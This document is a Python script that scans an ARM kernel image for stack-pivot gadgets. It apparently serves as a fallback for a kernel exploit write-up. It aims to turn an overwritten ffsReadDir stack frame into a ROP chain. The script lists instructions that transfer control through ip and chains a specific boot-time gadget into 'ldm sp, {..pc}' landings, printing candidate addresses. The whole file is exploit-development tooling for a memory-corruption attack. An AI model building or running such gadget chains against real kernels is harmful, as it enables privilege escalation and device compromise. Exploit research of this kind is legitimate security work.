#!/usr/bin/env python3
"""A fallback pivot for this kernel, in case the write-up's `ldm ip` chain fails
on hardware.  Informational: it prints candidates and always exits 0.

    pivot_scan.py <uImage>

When ffsReadDir's epilogue pops the overwritten frame (ADDRESSES-FXZC.md §4) the
attacker holds r4-r10, fp and pc, and on the path the trigger takes also a live
pointer in ip into the payload.  The write-up spends that pointer on
`ldm ip, {..., pc}`.  This scans for other ways to spend it:

  1. every instruction in the image that hands control to ip
  2. links through the boot-time gadget at 0xc00096c8 (__mmap_switched):

         mov sp, ip ; ldr ip, [sl, #0x10] ; add ip, ip, sl ; mov pc, ip

     With sl attacker-chosen this sets sp to the payload and jumps to
     A + [A] - 0x10 for any readable kernel word A.  Any landing on a real
     `ldm sp, {..pc}` is a second hop that pops its next frame from the payload.

"prev" is the word before a landing.  `sub sp, fp, #N` there means an ordinary
APCS epilogue, i.e. certainly code.  Anything else deserves a disassembly before
use: the one hit without it, 0xc054c844, is inside a font table (the same kind
of data the first session mistook for the only kind of gadget that can work).
The reverse trap exists too -- data can be a gadget when the single word is the
instruction you want, which is exactly what 0xc05455bc is.
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from kernelimage import (  # noqa: E402
    BASE, OP_ADD, OP_SUB, KernelImage, dp_imm, dp_reg, ldm, mov,
)

PIVOT = 0xC00096C8
PIVOT_WORDS = [mov(13, 12), 0xE59AC010, dp_reg(OP_ADD, 12, 12, 10), mov(15, 12)]
NAMES = "r0 r1 r2 r3 r4 r5 r6 r7 r8 r9 sl fp ip sp lr pc".split()


def near_apcs_frame(image, va):
    """An `mov ip, sp ; push {..}` occurs within 0x2000 bytes before ``va``.

    Weak: true almost anywhere within 8 KB after any function.  It rules out
    isolated data, nothing more.
    """
    for at in range(va, max(BASE, va - 0x2000), -4):
        if image.word(at) == mov(12, 13) and image.word(at + 4) & 0xFFFF0000 == 0xE92D0000:
            return True
    return False


def is_ldm_sp_pc(word):
    """cond=AL LDM with base sp that loads pc."""
    return (word >> 28 == 0xE and word & 0x0E000000 == 0x08000000 and word & 0x00100000
            and (word >> 16) & 0xF == 0xD and word & 0x8000)


def transfers(image):
    """Control transfers through ip.

    (name, [(VA, near an APCS frame?), ...]) for exact instruction words.
    """
    wanted = (
        ("blx ip", 0xE12FFF3C),
        ("bx ip", 0xE12FFF1C),
        ("mov pc, ip", mov(15, 12)),
        ("mov sp, ip", mov(13, 12)),
        ("ldr pc, [ip, ...]", None),
    )
    out = []
    for name, exact in wanted:
        hits = []
        for va, word in zip(range(BASE, image.end, 4), struct_words(image)):
            hit = word == exact if exact is not None else (
                word >> 28 == 0xE and (word >> 16) & 0xF == 0xC and (word & 0x0F) == 0xF
                and word & 0x0E000000 in (0x04000000, 0x06000000)
                and not word & (1 << 22))        # bit 22 set makes it ldrb, not ldr
            if hit:
                hits.append((va, near_apcs_frame(image, va)))
        out.append((name, hits))
    return out


def struct_words(image):
    import struct
    return struct.unpack_from("<%dI" % ((len(image.data) - 0x40) // 4), image.data, 0x40)


def links(image):
    """(A, [A], landing VA, landing word) for every landing on an `ldm sp, {..pc}`."""
    found = []
    for va, value in zip(range(BASE, image.end, 4), struct_words(image)):
        landing = (va + value - 0x10) & 0xFFFFFFFF
        if image.contains(landing) and is_ldm_sp_pc(image.word(landing)):
            found.append((va, value, landing, image.word(landing)))
    return found


def regs(word):
    return ",".join(NAMES[bit] for bit in range(16) if word >> bit & 1)


def main(argv):
    if len(argv) != 2:
        print(__doc__)
        return 2
    image = KernelImage(argv[1])

    print("=== fallback pivot gadget at 0x%08x ===" % PIVOT)
    got = image.words(PIVOT, 4)
    print(f"  words: {' '.join(f'{w:08x}' for w in got)}   "
          f"{'as expected' if got == PIVOT_WORDS else 'NOT AS EXPECTED'}")

    print("\n=== control transfers through ip ===")
    for name, hits in transfers(image):
        near = sum(1 for _va, is_near in hits if is_near)
        print(f"  {name:24s} {len(hits):4d} in the image, {near:4d} near an APCS frame")
        if len(hits) <= 8:
            for va, is_near in hits:
                print(f"      0x{va:08x}  {'near code' if is_near else 'isolated'}")

    print("\n=== links: gadget -> landing on `ldm sp, {..pc}` ===")
    for address, value, landing, word in links(image):
        before = image.word(landing - 4)
        is_apcs = before & 0xFFFFF000 == dp_imm(OP_SUB, 13, 11, 1) & 0xFFFFF000
        kind = "ldmia sp!" if word & (1 << 21) else "ldm sp"
        print(f"  sl=0x{address - 0x10:08x} reads [0x{address:08x}]={value:<10d} "
              f"-> 0x{landing:08x} {kind}, {{{regs(word)}}}   "
              f"prev={'sub sp, fp, #N' if is_apcs else '0x%08x' % before}")
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
